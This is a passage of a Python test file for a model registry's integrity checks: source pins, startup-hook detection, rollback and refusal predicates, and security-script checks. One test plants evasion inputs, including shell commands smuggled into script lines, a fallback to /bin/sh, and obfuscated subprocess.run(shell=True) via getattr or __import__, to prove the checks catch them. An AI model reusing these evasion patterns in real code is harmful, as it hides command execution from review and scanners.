            assert not _the_registry_and_m7_files_run_their_own_functions(), (
                "a module given a class of the same name", each.__name__)
    # The same changes with the import-time record agreeing with them, as a
    # record taken after the change would: what the file compiles to, the
    # class it defines and what it imports still fail the check.

    def recorded(patched, module, key, owner, attr, value):
        patched.setattr(owner, attr, value)
        patched.setitem(conftest.BOUND_AT_IMPORT[module.__name__][key], attr, value)

    with monkeypatch.context() as patched:
        patched.setattr(rollback, "__qualname__", "Registry.rollback")
        patched.setattr(rollback, "__module__", "registry.store")
        recorded(patched, store, "Registry", store.Registry, "rollback", rollback)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "other code, recorded"
    with monkeypatch.context() as patched:
        patched.setattr(shell, "__code__", rb.__code__)
        recorded(patched, store, "Registry", store.Registry, "rollback", shell)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "other globals, recorded"
    for label, changes in (
            ("another qualified name, recorded",
             ((replicated, "", replicated, "ReplicatedRegistry", renamed),
              (m7_regions, "", m7_regions, "ReplicatedRegistry", renamed))),
            ("another name, recorded",
             ((store, "Registry", store.Registry, "rollback", store.Registry.direct_write),)),
            ("an import rebound, recorded", ((m7_regions, "", m7_regions, "build", extra),)),
            ("a module rebound, recorded", ((audit, "", audit, "json", weights_model),))):
        with monkeypatch.context() as patched:
            for change in changes:
                recorded(patched, *change)
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
    # A file Python or pytest runs before the record, anywhere in the tree
    # outside the virtual environment.
    assert _startup_hooks_in_the_tree() == []
    for rel in ("sitecustomize.py", "lib/usercustomize.py", "x.pth", "conftest.py", "experiments/conftest.py",
                "sitecustomize/__init__.py", "hook-0.dist-info/METADATA", "pytest.ini", "tox.ini",
                "setup.cfg", "pyproject.toml", "tests/pytest.ini", "registry/hook.pth"):
        tree = tmp_path / ("hooks_" + rel.replace("/", "_").replace(".", "_"))
        (tree / rel).parent.mkdir(parents=True, exist_ok=True)
        (tree / rel).write_text("\n")
        (tree / "tests").mkdir(exist_ok=True)
        (tree / "tests" / "conftest.py").write_text("\n")
        found = _startup_hooks_in_the_tree(tree)
        assert rel in found or rel.split("/")[0] in found, (rel, found)
        assert not _the_registry_and_m7_files_run_their_own_functions(root=tree), rel
    # The nine files and their imports are compiled from source: a module whose
    # bytecode is cached beside its source fails the check, and so does a spec
    # caching under a folder other than conftest's.
    assert conftest.CACHED_ELSEWHERE == set()
    conftest.CACHED_ELSEWHERE.add("experiments/__init__.py")
    try:
        assert not _the_registry_and_m7_files_run_their_own_functions(), "bytecode beside its source"
    finally:
        conftest.CACHED_ELSEWHERE.discard("experiments/__init__.py")
    import importlib.util
    beside = importlib.util.spec_from_file_location("beside", tmp_path / "pkg" / "beside.py")
    beside.cached = str(tmp_path / "pkg" / "__pycache__" / "beside.cpython-313.pyc")
    beside_module = importlib.util.module_from_spec(beside)
    assert conftest.cached_elsewhere([beside_module], tmp_path, conftest.NO_BYTECODE) == {"pkg/beside.py"}
    beside.cached = str(pathlib.Path(conftest.NO_BYTECODE) / "beside.cpython-313.pyc")
    assert conftest.cached_elsewhere([beside_module], tmp_path, conftest.NO_BYTECODE) == set()
    installed = importlib.util.spec_from_file_location(
        "installed", tmp_path / ".venv" / "lib" / "installed.py")
    installed.cached = str(tmp_path / ".venv" / "lib" / "__pycache__" / "installed.cpython-313.pyc")
    assert conftest.cached_elsewhere([importlib.util.module_from_spec(installed)], tmp_path,
                                     conftest.NO_BYTECODE) == set(), "the virtual environment is not ours"
    # The load record reads a module's file from its __file__ and from its
    # spec's origin, so a module that deletes its own __file__ is still read.
    import importlib.util
    spec = importlib.util.spec_from_file_location("hidden", tmp_path / "pkg" / "hidden.py")
    spec.has_location = False
    hidden = importlib.util.module_from_spec(spec)
    assert "__file__" not in vars(hidden)
    assert conftest.repository_files([hidden], tmp_path) == {"pkg/hidden.py"}
    # A record taken after another repository module ran: one outside the
    # nine files' imports, or a test module.
    for label, extra_file in (("a module outside their imports ran first", "experiments/m6_canary.py"),
                              ("a test module ran first", "tests/test_experiments.py")):
        assert extra_file not in conftest.LOADED_AT_RECORD, label
        conftest.LOADED_AT_RECORD.add(extra_file)
        try:
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
        finally:
            conftest.LOADED_AT_RECORD.discard(extra_file)
    for rel in _RUN_FROM_THEIR_FILES:
        fewer = tuple(r for r in _RUN_FROM_THEIR_FILES if r != rel)
        assert not _the_registry_and_m7_files_run_their_own_functions(fewer), rel
    assert _the_registry_and_m7_files_run_their_own_functions()


def test_the_import_pins_fail_on_a_pin_dropped_or_wrong_an_edited_module_or_a_new_import(monkeypatch, tmp_path):
    """The check behind "every module of this repository that those nine
    files import ... is held to a pinned SHA-256" fails when any pin is
    dropped or carries another digest, when any pinned module's source is
    edited, when one of the nine files imports a repository module the table
    does not pin (absolutely, relatively, from a top-level package no
    other file uses, or from a folder with no __init__.py), and when the closure is read from fewer than the nine."""
    assert _the_modules_the_nine_import_are_pinned()
    for rel in sorted(_IMPORTED_BY_THE_NINE_SHA256):
        with monkeypatch.context() as patched:
            patched.delitem(_IMPORTED_BY_THE_NINE_SHA256, rel)
            assert not _the_modules_the_nine_import_are_pinned(), ("dropped", rel)
        with monkeypatch.context() as patched:
            patched.setitem(_IMPORTED_BY_THE_NINE_SHA256, rel, "0" * 64)
            assert not _the_modules_the_nine_import_are_pinned(), ("wrong digest", rel)
    copy = tmp_path / "tree"
    for rel in set(_IMPORTED_BY_THE_NINE_SHA256) | set(_RUN_FROM_THEIR_FILES):
        (copy / rel).parent.mkdir(parents=True, exist_ok=True)
        (copy / rel).write_bytes((_ROOT / rel).read_bytes())
    (copy / "scripts").mkdir()
    (copy / "scripts" / "unpinned.py").write_text("X = 1\n")
    assert _the_modules_the_nine_import_are_pinned(copy)
    for rel in sorted(_IMPORTED_BY_THE_NINE_SHA256):
        was = (copy / rel).read_text()
        (copy / rel).write_text(was + "\nPINNED_EDIT = 1\n")
        assert not _the_modules_the_nine_import_are_pinned(copy), ("edited", rel)
        (copy / rel).write_text(was)
    (copy / "monitor" / "extra.py").write_text("X = 1\n")
    lineage = (copy / "registry" / "lineage.py").read_text()
    (copy / "registry" / "lineage.py").write_text(lineage + "\nfrom monitor import extra\n")
    assert not _the_modules_the_nine_import_are_pinned(copy), "a new import of an unpinned module"
    (copy / "registry" / "lineage.py").write_text(lineage)
    assert _the_modules_the_nine_import_are_pinned(copy)
    # Through another: a pinned module the nine import (not one of the nine)
    # imports an unpinned one, with that module's own pin retaken.
    scenes = (copy / "generator" / "scenes.py").read_text()
    (copy / "generator" / "scenes.py").write_text(scenes + "\nfrom monitor import extra\n")
    retaken = hashlib.sha256(ast.unparse(ast.parse((copy / "generator" / "scenes.py").read_bytes()))
                             .encode()).hexdigest()
    with monkeypatch.context() as patched:
        patched.setitem(_IMPORTED_BY_THE_NINE_SHA256, "generator/scenes.py", retaken)
        assert not _the_modules_the_nine_import_are_pinned(copy), "a new import through another"
    (copy / "generator" / "scenes.py").write_text(scenes)
    # A relative import, and an import of a top-level package no other file
    # uses, each with the importing module's pin retaken.
    (copy / "registry" / "extra.py").write_text("X = 1\n")
    (copy / "newtop").mkdir()
    (copy / "newtop" / "__init__.py").write_text("X = 1\n")
    for added in ("\nfrom .extra import X\n", "\nfrom . import extra\n", "\nimport newtop\n",
                  "\nfrom scripts import unpinned\n"):
        (copy / "registry" / "lineage.py").write_text(lineage + added)
        retaken = hashlib.sha256(ast.unparse(ast.parse((copy / "registry" / "lineage.py").read_bytes()))
                                 .encode()).hexdigest()
        with monkeypatch.context() as patched:
            patched.setitem(_IMPORTED_BY_THE_NINE_SHA256, "registry/lineage.py", retaken)
            assert not _the_modules_the_nine_import_are_pinned(copy), ("an unpinned import", added)
    (copy / "registry" / "lineage.py").write_text(lineage)
    assert _the_modules_the_nine_import_are_pinned(copy)
    assert not _the_modules_the_nine_import_are_pinned(rels=_RUN_FROM_THEIR_FILES[:4]), "fewer files"


def test_the_no_state_predicates_fail_on_each_counter_identity_clock_file_and_module_they_compare(monkeypatch):
    """The rollback predicate fails when the rollback swaps the replicated
    registry's registry, changes its last sends, logs another clock than the
    one handed, renames its action or returns a number, and when it keeps
    state in any of the five registry modules. The refusal predicate fails
    when a refusal rewrites a file in place, changes a replicated-registry
    attribute, its sequence or its last sends, swaps its registry or its
    network, creates a folder under results/, or keeps state in any of the
    five registry modules."""
    from registry import replicated, store
    from registry.store import GateRefusal
    rb, rr_rb = store.Registry.rollback, replicated.ReplicatedRegistry.rollback
    promote, rr_promote = store.Registry.promote, replicated.ReplicatedRegistry.promote
    modules = _registry_modules()
    names = [m.__name__ for m in modules]

    def rr_reg_swap(self, *a):
        rr_rb(self, *a)
        self.reg = _SentLog()

    def last_sent(self, *a):
        rr_rb(self, *a)
        self.last_sent["a"] = 99

    def other_clock(self, clock, *a):
        return rb(self, clock + 1, *a)

    def renamed(self, *a):
        done = rb(self, *a)
        tip = self.audit.entries[-1]
        tip["action"] = "revert"
        del tip["this"]
        tip["this"] = audit_hash(tip)
        return done

    def a_number(self, *a):
        rb(self, *a)
        return 1.0

    def keeps_in(name):
        def kept(self, *a):
            {m.__name__: m for m in _registry_modules()}[name].HELD["kept"] = 1
            return rb(self, *a)
        return kept

    cases = [("rr_reg_swap", replicated.ReplicatedRegistry, rr_reg_swap),
             ("last_sent", replicated.ReplicatedRegistry, last_sent),
             ("other_clock", store.Registry, other_clock),
             ("renamed", store.Registry, renamed),
             ("a_number", store.Registry, a_number)] + [
        ("module state in " + name, store.Registry, keeps_in(name)) for name in names]
    for name, owner, value in cases:
        with monkeypatch.context() as patched:
            for held in modules:
                patched.setattr(held, "HELD", {}, raising=False)
            patched.setattr(owner, "rollback", value)
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), name

    probe = _ROOT / "tests" / "refused-promotion-probe.txt"
    folder = _ROOT / "results" / "refused-promotion-probe"

    def rewrite(_self):
        (_ROOT / "tests" / "refused-promotion-probe.txt").write_text("after")

    def under_results(_self):
        if not (_ROOT / "results" / "refused-promotion-probe").exists():
            (_ROOT / "results" / "refused-promotion-probe").mkdir()

    def wrap(owner_promote, side):
        def wrapped(self, *a):
            try:
                return owner_promote(self, *a)
            except GateRefusal:
                side(self)
                raise
        return wrapped

    def module_side(name):
        def side(_self):
            {m.__name__: m for m in _registry_modules()}[name].HELD["tried"] = 1
        return side

    sides = [("a file rewritten in place", store.Registry, promote, rewrite),
             ("a folder under results/", store.Registry, promote, under_results),
             ("a replicated-registry attribute", replicated.ReplicatedRegistry, rr_promote,
              lambda s: setattr(s, "tried", 1)),
             ("its sequence", replicated.ReplicatedRegistry, rr_promote,
              lambda s: setattr(s, "seq", s.seq + 1)),
             ("its last sends", replicated.ReplicatedRegistry, rr_promote,
              lambda s: s.last_sent.update(a=99)),
             ("its registry swapped", replicated.ReplicatedRegistry, rr_promote,
              lambda s: setattr(s, "reg", _SentLog())),
             ("its network swapped", replicated.ReplicatedRegistry, rr_promote,
              lambda s: setattr(s, "net", _SentLog()))] + [
        ("module state in " + name, store.Registry, promote, module_side(name)) for name in names]
    for name, owner, real, side in sides:
        try:
            probe.write_text("before")
            with monkeypatch.context() as patched:
                for held in modules:
                    patched.setattr(held, "HELD", {}, raising=False)
                patched.setattr(owner, "promote", wrap(real, side))
                assert not _a_refused_promotion_writes_no_audit_entry(), name
        finally:
            if probe.exists():
                probe.unlink()
            if folder.exists():
                folder.rmdir()


def test_the_no_state_predicates_fail_on_each_use_table_and_change_their_paragraph_lists(monkeypatch):
    """The rollback predicate fails when the rollback, catching the error,
    makes each use the paragraph lists on a stand-in (an attribute lookup, an
    item read, an iteration, a comparison, a hash, a string form) or a length
    on each table but models; when it replaces a table, makes an extra send,
    returns None on the registry, or leaves the pointer where it was; and both
    predicates fail on a registry or a log of another class. The refusal
    predicate fails when a refusal rewrites a file with the same size,
    rewrites it and restores its modification time, or only touches it."""
    from experiments import common as factory
    from registry import audit, replicated, store
    from registry.store import GateRefusal
    rb, rr_rb, promote = store.Registry.rollback, replicated.ReplicatedRegistry.rollback, \
        store.Registry.promote

    def using(use):
        def wrapped(self, *a):
            try:
                use(self)
            except Exception:
                swallowed = True
            return rb(self, *a)
        return wrapped

    uses = (("attribute lookup", lambda s: s.models.get),
            ("item read", lambda s: s.models["v1"]),
            ("iteration", lambda s: iter(s.models)),
            ("comparison", lambda s: s.models == {}),
            ("hash", lambda s: hash(s.models)),
            ("string form", lambda s: str(s.models)),
            ("approvals", lambda s: len(s.approvals)),
            ("approved_artifact", lambda s: len(s.approved_artifact)),
            ("approved_weights", lambda s: len(s.approved_weights)))
    for name, use in uses:
        with monkeypatch.context() as patched:
            patched.setattr(store.Registry, "rollback", using(use))
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), name

    def replaces(self, *a):
        self.approvals = {}
        return rb(self, *a)

    def extra_send(self, *a):
        rr_rb(self, *a)
        self.net.send(17, "control", "a", "extra")

    def returns_none(self, *a):
        rb(self, *a)
        return None

    def stays(self, clock, version, reason):
        was = self.desired
        done = rb(self, clock, version, reason)
        self.desired = was
        return done

    for name, owner, value in (("replaces", store.Registry, replaces),
                               ("extra send", replicated.ReplicatedRegistry, extra_send),
                               ("returns None", store.Registry, returns_none),
                               ("stays", store.Registry, stays)):
        with monkeypatch.context() as patched:
            patched.setattr(owner, "rollback", value)
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), name

    class OtherRegistry(store.Registry):
        pass

    class OtherLog(audit.AuditLog):
        pass

    def other_registry():
        log = audit.AuditLog()
        return OtherRegistry(log), log

    def other_log():
        log = OtherLog()
        return store.Registry(log), log

    for name, made in (("registry", other_registry), ("log", other_log)):
        with monkeypatch.context() as patched:
            patched.setattr(factory, "new_registry", made)
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), name
            assert not _a_refused_promotion_writes_no_audit_entry(), name

    probe = _ROOT / "tests" / "refused-promotion-probe.txt"

    def same_size(_self):
        (_ROOT / "tests" / "refused-promotion-probe.txt").write_text("BEFORE")

    def time_kept(_self):
        import os
        path = _ROOT / "tests" / "refused-promotion-probe.txt"
        stat = path.stat()
        path.write_text("BEFORE")
        os.utime(path, ns=(stat.st_atime_ns, stat.st_mtime_ns))

    def touched(_self):
        import os
        path = _ROOT / "tests" / "refused-promotion-probe.txt"
        stat = path.stat()
        os.utime(path, ns=(stat.st_atime_ns, stat.st_mtime_ns + 1000))

    def wrap(side):
        def wrapped(self, *a):
            try:
                return promote(self, *a)
            except GateRefusal:
                side(self)
                raise
        return wrapped

    for name, side in (("same size", same_size), ("time kept", time_kept), ("touched", touched)):
        try:
            probe.write_text("before")
            with monkeypatch.context() as patched:
                patched.setattr(store.Registry, "promote", wrap(side))
                assert not _a_refused_promotion_writes_no_audit_entry(), name
        finally:
            if probe.exists():
                probe.unlink()


def test_m7_s_writes_at_run_time_are_only_through_the_replicated_registry(monkeypatch):
    """One M7 run writes the pointer once before its replicated registry is
    built and then only from inside that registry's promote and rollback;
    the M7 sentence's predicate fails when a step writes directly or calls
    the registry's own rollback during an M7 run; a rollback the replicated
    registry leaves to a later step is recorded as made outside it; a store of
    the pointer from a fleet step, even of the value it holds, is recorded; a
    run whose robots are not read at the replica is recorded; and the writers
    and the pointer are restored after."""
    from fleet import robot
    from registry import replicated, store
    assert _m7_writes_at_run_time() == [("promote", False, False), ("promote", True, True),
                                        ("rollback", True, True), ("read at the replica", True)]
    assert not hasattr(store.Registry, "desired")
    step, writers = replicated.ReplicatedRegistry.step, (
        store.Registry.promote, store.Registry.rollback, store.Registry.direct_write,
        store.Registry.silent_write)
    done = []

    def direct(self, clock):
        if not done and len(self.regions) == 3 and self.reg.desired == "v1" and clock > 0:
            done.append(clock)
            self.reg.direct_write(clock, self.reg.desired)
        return step(self, clock)

    def around(self, clock):
        if not done and len(self.regions) == 3 and self.reg.desired == "v1" and clock > 0:
            done.append(clock)
            self.reg.rollback(clock, self.reg.desired, "again")
        return step(self, clock)

    for name, value, census in (("direct", direct, ("direct_write", True, False)),
                                ("around", around, ("rollback", True, False))):
        del done[:]
        with monkeypatch.context() as patched:
            patched.setattr(replicated.ReplicatedRegistry, "step", value)
            assert not _replicas_get_the_pointer_only_through_the_replicated_registry(), name
            del done[:]
            assert census in _m7_writes_at_run_time(), name
        assert done, name

    rr_rollback, pending = replicated.ReplicatedRegistry.rollback, []

    def deferred(self, clock, version, reason):
        if len(self.regions) != 3:
            return rr_rollback(self, clock, version, reason)
        pending.append((version, reason))

    def later(self, clock):
        if pending:
            version, reason = pending.pop()
            self.reg.rollback(clock, version, reason)
        return step(self, clock)

    with monkeypatch.context() as patched:
        patched.setattr(replicated.ReplicatedRegistry, "rollback", deferred)
        patched.setattr(replicated.ReplicatedRegistry, "step", later)
        assert _m7_writes_at_run_time() == [("promote", False, False), ("promote", True, True),
                                            ("rollback", True, False),
                                            ("read at the replica", True)]

    tick = robot.Fleet.tick

    def same_value(self, registry, *a, **k):
        registry.desired = registry.desired
        return tick(self, registry, *a, **k)

    def at_the_registry(self, registry, loader, abstain_below=0.0, target=None):
        return tick(self, registry, loader, abstain_below)

    for name, value, census in (
            ("same value", same_value, ("store", True, False)),
            ("at the registry", at_the_registry, ("read at the replica", False))):
        with monkeypatch.context() as patched:
            patched.setattr(robot.Fleet, "tick", value)
            assert census in _m7_writes_at_run_time(), name
            assert not _replicas_get_the_pointer_only_through_the_replicated_registry(), name
    assert not hasattr(store.Registry, "desired")
    assert (store.Registry.promote, store.Registry.rollback, store.Registry.direct_write,
            store.Registry.silent_write) == writers


def test_the_m7_predicate_fails_on_each_replica_clause_its_sentence_names(monkeypatch):
    """The M7 sentence's predicate fails, each case breaking one clause and
    leaving the others true, when the replicas do not start from the
    registry's pointer, when a promote through the replicated registry does
    not reach them, when a rollback through it reaches them only after the
    next write, when a write around it after the acknowledgement reaches
    them, and when a resend still pending carries the pointer as first sent
    rather than as it now stands."""
    from fleet.network import CONTROL
    from registry import replicated
    base = replicated.ReplicatedRegistry
    assert _replicas_get_the_pointer_only_through_the_replicated_registry()

    class Start(base):
        def __init__(self, *a, **k):
            super().__init__(*a, **k)
            for replica in self.replicas.values():
                replica.desired = "v0"

    class Through(base):
        def promote(self, clock, version):
            if (clock, version) != (5, "v2"):
                return base.promote(self, clock, version)
            self.reg.promote(clock, version)
            self.seq += 1
            self.last_sent = {r: 10 ** 9 for r in self.regions}

    class Back(base):
        held = None

        def rollback(self, clock, version, reason):
            if clock != 200:
                return base.rollback(self, clock, version, reason)
            self.reg.rollback(clock, version, reason)
            self.seq += 1
            self.held = (self.seq, self.reg.desired)
            self.last_sent = {r: 10 ** 9 for r in self.regions}

        def step(self, clock):
            if clock == 400 and self.held:
                for r in self.regions:
                    self.net.send(clock, CONTROL, r, self.held)
                    self.last_sent[r] = clock
                self.held = None
            return base.step(self, clock)

    class Around(base):
        def step(self, clock):
            if clock == 400:
                self.seq += 1
                for r in self.regions:
                    self.net.send(clock, CONTROL, r, (self.seq, self.reg.desired))
                    self.last_sent[r] = clock
            return base.step(self, clock)

    class Pending(base):
        def __init__(self, *a, **k):
            super().__init__(*a, **k)
            self.first = {}

        def _send(self, clock, region):
            payload = self.first.setdefault(self.seq, (self.seq, self.reg.desired))
            self.net.send(clock, CONTROL, region, payload)
            self.last_sent[region] = clock

    for name, cls in (("start", Start), ("through", Through), ("back", Back),
                      ("around", Around), ("pending", Pending)):
        with monkeypatch.context() as patched:
            patched.setattr(replicated, "ReplicatedRegistry", cls)
            assert not _replicas_get_the_pointer_only_through_the_replicated_registry(), name
    assert replicated.ReplicatedRegistry is base


def test_the_no_state_predicates_fail_on_a_log_entry_a_registry_value_or_a_replica_written(monkeypatch):
    """The refusal predicate fails when a refusal appends an audit entry,
    rewrites one in place, moves the pointer, rewrites an approval, or
    writes a replica's pointer; the rollback predicate fails when the
    replicated rollback writes a replica's pointer; the scope predicate
    fails with a file dropped from the rollback pins; and the M7 sentence's
    predicate fails with a file dropped from the M7 pins or a pin that no
    longer matches."""
    from registry import replicated, store
    from registry.store import GateRefusal
    promote, rr_promote, rr_rb = store.Registry.promote, replicated.ReplicatedRegistry.promote, \
        replicated.ReplicatedRegistry.rollback

    def wrap(real, side):
        def wrapped(self, *a):
            try:
                return real(self, *a)
            except GateRefusal:
                side(self)
                raise
        return wrapped

    def rewrite_entry(s):
        if s.audit.entries:
            s.audit.entries[-1]["actor"] = "someone"

    def rewrite_approval(s):
        for version in list(s.approvals):
            s.approvals[version] = "someone"

    def replica_side(s):
        for replica in s.replicas.values():
            replica.desired = "v9"

    sides = (("an audit entry", store.Registry, promote,
              lambda s: s.audit.append(4, "gate", "refused", {})),
             ("an entry rewritten", store.Registry, promote, rewrite_entry),
             ("the pointer moved", store.Registry, promote, lambda s: setattr(s, "desired", "v9")),
             ("an approval rewritten", store.Registry, promote, rewrite_approval),
             ("a replica written", replicated.ReplicatedRegistry, rr_promote, replica_side))
    for name, owner, real, side in sides:
        with monkeypatch.context() as patched:
            patched.setattr(owner, "promote", wrap(real, side))
            assert not _a_refused_promotion_writes_no_audit_entry(), name

    def replica_rollback(self, *a):
        rr_rb(self, *a)
        for replica in self.replicas.values():
            replica.desired = "v1"

    with monkeypatch.context() as patched:
        patched.setattr(replicated.ReplicatedRegistry, "rollback", replica_rollback)
        assert not _registry_records_the_clock_it_is_handed_and_returns_no_time()

    for rel in sorted(_ROLLBACK_PATH_SHA256):
        with monkeypatch.context() as patched:
            patched.delitem(_ROLLBACK_PATH_SHA256, rel)
            assert not _the_no_state_checks_read_the_registry_modules_and_refuse_what_they_cannot_read(), rel
        with monkeypatch.context() as patched:
            patched.setitem(_ROLLBACK_PATH_SHA256, rel, "0" * 64)
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), rel
    for rel in sorted(_M7_PATH_SHA256):
        with monkeypatch.context() as patched:
            patched.delitem(_M7_PATH_SHA256, rel)
            assert not _replicas_get_the_pointer_only_through_the_replicated_registry(), rel
        with monkeypatch.context() as patched:
            patched.setitem(_M7_PATH_SHA256, rel, "0" * 64)
            assert not _replicas_get_the_pointer_only_through_the_replicated_registry(), rel


def test_the_hash_predicates_refuse_a_key_on_one_action_or_on_a_child_record(monkeypatch):
    """The chain's predicate fails when only one action's entries are keyed,
    only the entries whose payload the registry's rollback writes, only
    another approver's, or only entries of a shape the registry does not
    write; and the record predicate fails when only records with a parent are,
    only records whose metrics differ from the built one's, or only records
    whose container digest does."""
    from registry import audit
    assert _the_audit_chain_is_unkeyed_sha256() and _both_record_hashes_are_unkeyed_sha256()
    real_hash, real_sha = audit._hash, lineage.sha_of
    built = common.build()[1]
    for keyed in (lambda e: e.get("action") == "promote",
                  lambda e: "gate" in e.get("payload", {}),
                  lambda e: e.get("actor") == "someone-else",
                  lambda e: e.get("action") == "act"):
        with monkeypatch.context() as patched:
            patched.setattr(audit, "_hash", lambda e, keyed=keyed: real_hash(dict(e, key=1))
                            if keyed(e) else real_hash(e))
            assert not _the_audit_chain_is_unkeyed_sha256()
    for keyed in (lambda o: o.get("parent"),
                  lambda o: "metrics" in o and o["metrics"] != built["metrics"],
                  lambda o: "container_digest" in o
                  and o["container_digest"] != built["container_digest"]):
        with monkeypatch.context() as patched:
            patched.setattr(lineage, "sha_of", lambda o, keyed=keyed: real_sha(dict(o, key=1))
                            if isinstance(o, dict) and keyed(o) else real_sha(o))
            assert not _both_record_hashes_are_unkeyed_sha256()


def test_the_file_predicates_refuse_each_second_spelling(tmp_path):
    """On a copy of the tree, each file-reading predicate holds, and fails on
    each edit that keeps its sentence's spelling out of its first reading: a
    quoted or indirect init, a second bandit run by the other docker
    spelling or later on a line, BANDIT bound by printf, a command after an
    image or HERE assignment, a Secret inside a list of another kind, a
    python that falls back to a shell, subprocess imported in a rebuild
    folder or under a .terraform .gitignore does not leave out, a seventh
    launch through an alias, getattr or __import__, another module's
    subprocess read outside tests/, a scanner's table heading, tests line or
    finding line, a JSON key in a reader file, a SARIF report, a report under
    a top-level .terraform, and hashlib handed on or hmac imported. A
    docstring added to the suite's python_bin keeps the six-runs predicate."""
    import shutil
    root = tmp_path / "tree"
    shutil.copytree(_ROOT, root, symlinks=True, ignore=shutil.ignore_patterns(
        ".venv", ".git", ".terraform", ".results_rebuild*", "__pycache__", ".pytest_cache"))
    hashes = lambda r: _weak_hash_uses(r) == []
    cases = (
        (_init_takes_no_backend_and_a_read_only_lock, "scripts/tf_check.sh", None,
         "run 'init' -input=false\n"),
        (_init_takes_no_backend_and_a_read_only_lock, "scripts/tf_check.sh", None, "r=run; $r init\n"),
        (_the_bandit_digest_is_labeled_its_version, "scripts/security_scan.sh", None,
         "echo x; docker container run --rm ghcr.io/pycqa/bandit/bandit:latest -r /src\n"),
        (_the_bandit_digest_is_labeled_its_version, "scripts/security_scan.sh", None,
         "docker container run --rm ghcr.io/pycqa/bandit/bandit:latest -r /src\n"),
        (_the_bandit_digest_is_labeled_its_version, "scripts/security_scan.sh", None,
         'printf -v BANDIT "%s" x\n'),
        (_the_scan_refuses_a_name_gitleaks_exempts, "scripts/security_scan.sh",
         '"  # gitleaks v8.30.1', '"; gitleaks detect  # gitleaks v8.30.1'),
        (_the_scan_refuses_a_name_gitleaks_exempts, "scripts/security_scan.sh",
         '&& pwd)"', '&& pwd)"; exec true'),
        (_one_token_secret_names_the_trainer_account, "k8s/extra.yaml", None,
         "apiVersion: v1\nkind: SecretList\nitems:\n- apiVersion: v1\n  kind: Secret\n"
         "  metadata:\n    name: extra\n    namespace: fleetrb\n  type: Opaque\n"),
        (_six_subprocess_runs_in_the_mutation_suite, "scripts/mutation_suite.py",
         "else sys.executable", 'else "/bin/sh"'),
        (_six_subprocess_runs_in_the_mutation_suite, ".results_rebuild-0/probe.py", None,
         "import subprocess\n"),
        (_six_subprocess_runs_in_the_mutation_suite, "k8s/.terraform/probe.py", None,
         "import subprocess\n"),
        (_six_subprocess_runs_in_the_mutation_suite, "scripts/mutation_suite.py", None,
         "\n\ndef _shell(cmd):\n    launch = subprocess.run\n    return launch(cmd, shell=True)\n"),
        (_six_subprocess_runs_in_the_mutation_suite, "scripts/mutation_suite.py", None,
         "\n\ndef _shell(cmd):\n    return getattr(subprocess, 'run')(cmd, shell=True)\n"),
        (_six_subprocess_runs_in_the_mutation_suite, "scripts/mutation_suite.py", None,
         "\n\ndef _shell(cmd):\n    return __import__('sub' 'process').run(cmd, shell=True)\n"),
        (_six_subprocess_runs_in_the_mutation_suite, "scripts/x.py", None,
         "import importlib\nm = importlib.import_module('scripts.mutation_suite')\n"
         "m.subprocess.run('trivy', shell=True)\n"),
        (_no_scanner_report_is_kept_and_no_test_runs_trivy, "scan.txt", None, "Report" + " Summary\n"),
        (_no_scanner_report_is_kept_and_no_test_runs_trivy, "notes.txt", None,
         "KSV-" "0014 (HIGH): x\n"),
        (_no_scanner_report_is_kept_and_no_test_runs_trivy, "tests/test_experiments.py", None,
         '# {"Schema' 'Version": 2}\n'),
        (_no_scanner_report_is_kept_and_no_test_runs_trivy, "trivy.sarif", None,
         '{"$' 'schema": "x", "runs": [{"results": [{"rule' 'Id": "AVD-KSV-0014"}]}]}\n'),
        (_no_scanner_report_is_kept_and_no_test_runs_trivy, "scan.txt", None,
         "Tests: 1 (SUCCESS" "ES: 0, FAILURES: 1)\n"),
        (_no_scanner_report_is_kept_and_no_test_runs_trivy, ".terraform/report.json", None,
         '{"Schema' 'Version": 2}\n'),
        (hashes, "scripts/h.py", None, "import hashlib\nh = getattr(hashlib, 'md5')\n"),
        (hashes, "scripts/h.py", None, "import hashlib\nclass H:\n    lib = hashlib\n"),
        (hashes, "scripts/h.py", None, "import hmac\n"),
    )
    for holds in {c[0] for c in cases}:
        assert holds(root), holds
    for holds, rel, find, replace in cases:
        path = root / rel
        was = path.read_text() if path.exists() else None
        if find is None:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text((was or "") + replace)
        else:
            assert was.count(find) == 1, (rel, find)
            path.write_text(was.replace(find, replace))
        assert not holds(root), (rel, replace)
        if was is None:
            path.unlink()
        else:
            path.write_text(was)
        assert holds(root), (rel, replace)
    suite = root / "scripts" / "mutation_suite.py"
    was = suite.read_text()
    assert was.count("def python_bin():\n") == 1
    suite.write_text(was.replace("def python_bin():\n",
                                 'def python_bin():\n    """The python the suite runs."""\n'))
    assert _six_subprocess_runs_in_the_mutation_suite(root)
    suite.write_text(was)


def test_each_control_sentence_is_published_once_and_holds_in_the_tree():
    """Each sentence in _CONTROL_SENTENCES appears once in its file, and the
    property it states holds in the code, script, manifest or reading it names.
    A pinned file whose source moved is named first."""
    texts = {rel: " ".join((_ROOT / rel).read_text().split()) for rel in ("README.md", "SECURITY.md")}
    moved = sorted(rel for rel, sha in _rollback_path_sources().items()
                   if sha != _ROLLBACK_PATH_SHA256[rel])
    assert not moved, ("the rollback path is pinned by source and these files moved; read them "
                       "and take the pins in _ROLLBACK_PATH_SHA256 again: %s" % moved)
    moved = sorted(rel for rel, sha in _M7_PATH_SHA256.items()
                   if hashlib.sha256(ast.unparse(ast.parse((_ROOT / rel).read_bytes())).encode())
                   .hexdigest() != sha)
    assert not moved, ("the files M7 runs are pinned by source and these moved; read them "
                       "and take the pins in _M7_PATH_SHA256 again: %s" % moved)
    moved = sorted(rel for rel, sha in _IMPORTED_BY_THE_NINE_SHA256.items()
                   if hashlib.sha256(ast.unparse(ast.parse((_ROOT / rel).read_bytes())).encode())
                   .hexdigest() != sha)
    assert not moved, ("the modules the nine checked files import are pinned by source and these "
                       "moved; read them and take the pins in _IMPORTED_BY_THE_NINE_SHA256 again: %s"
                       % moved)
    for rel, sentence, holds in _CONTROL_SENTENCES:
        assert texts[rel].count(sentence) == 1, (rel, sentence)
        assert holds(), (rel, sentence)


